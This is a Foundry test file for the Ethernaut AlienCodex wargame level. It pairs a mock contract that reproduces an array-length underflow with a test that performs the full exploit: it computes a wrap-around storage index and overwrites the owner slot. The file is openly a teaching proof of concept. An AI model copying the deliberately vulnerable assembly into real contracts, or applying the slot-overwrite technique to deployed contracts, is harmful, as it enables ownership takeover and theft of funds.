// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";

/// @notice Solidity 0.8 mock faithfully reproducing Ethernaut's Solidity 0.5.0 AlienCodex storage layout and array underflow.
contract AlienCodexMock {
    // SLOT 0: _owner (20 bytes) + contact (1 byte) packed together
    address private _owner;
    bool public contact;

    // SLOT 1: dynamic array length; elements start at keccak256(abi.encode(1))
    bytes32[] public codex;

    constructor() {
        _owner = msg.sender;
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier contacted() {
        assert(contact);
        _;
    }

    function makeContact() public {
        contact = true;
    }

    function record(bytes32 _content) public contacted {
        codex.push(_content);
    }

    /// @dev Reproduces Solidity 0.5.0 unchecked `codex.length--` on Slot 1.
    function retract() public contacted {
        assembly {
            let len := sload(1)
            sstore(1, sub(len, 1))
        }
    }

    /// @dev Reproduces Solidity 0.5.0 `codex[i] = _content` (bounds check + modular 256-bit slot addition).
    function revise(uint256 i, bytes32 _content) public contacted {
        assembly {
            let len := sload(1)
            if iszero(lt(i, len)) { revert(0, 0) }
            mstore(0x00, 1)
            let baseSlot := keccak256(0x00, 0x20)
            sstore(add(baseSlot, i), _content)
        }
    }
}

contract AlienCodexTest is Test {
    AlienCodexMock public alienCodex;

    address public deployer = makeAddr("deployer");
    address public player = makeAddr("player");

    function setUp() public {
        vm.prank(deployer);
        alienCodex = new AlienCodexMock();
    }

    function test_InitialStateAndPackedSlot0() public view {
        assertEq(alienCodex.owner(), deployer);
        assertFalse(alienCodex.contact());

        // Slot 0 holds _owner in the lowest 20 bytes
        bytes32 slot0 = vm.load(address(alienCodex), bytes32(uint256(0)));
        assertEq(address(uint160(uint256(slot0))), deployer);

        // Slot 1 holds codex.length == 0
        bytes32 slot1 = vm.load(address(alienCodex), bytes32(uint256(1)));
        assertEq(uint256(slot1), 0);
    }

    function test_UnderflowArrayLengthAndOverwriteOwner() public {
        vm.startPrank(player);

        // 1. Pass the `contacted` modifier
        alienCodex.makeContact();
        assertTrue(alienCodex.contact());

        // 2. Underflow codex.length from 0 -> type(uint256).max (2^256 - 1)
        alienCodex.retract();
        bytes32 slot1AfterRetract = vm.load(address(alienCodex), bytes32(uint256(1)));
        assertEq(uint256(slot1AfterRetract), type(uint256).max, "codex.length did not underflow to MAX");

        // 3. Compute index i so (baseSlot + i) wraps modulo 2^256 to Slot 0
        uint256 baseSlot = uint256(keccak256(abi.encode(uint256(1))));
        uint256 indexForSlot0 = (type(uint256).max - baseSlot) + 1;

        // Verify wrap-around math hits Slot 0
        unchecked {
            assertEq(baseSlot + indexForSlot0, 0, "Wrap-around did not land on Slot 0");
        }

        // 4. Right-align player address in 32 bytes and overwrite Slot 0 (_owner)
        bytes32 payload = bytes32(uint256(uint160(player)));
        alienCodex.revise(indexForSlot0, payload);

        vm.stopPrank();

        assertEq(alienCodex.owner(), player, "Owner was not overwritten with player");
        console2.log("Local PoC Success: baseSlot =", baseSlot);
        console2.log("Local PoC Success: indexForSlot0 =", indexForSlot0);
        console2.log("Local PoC Success: owner is now =", alienCodex.owner());
    }
}
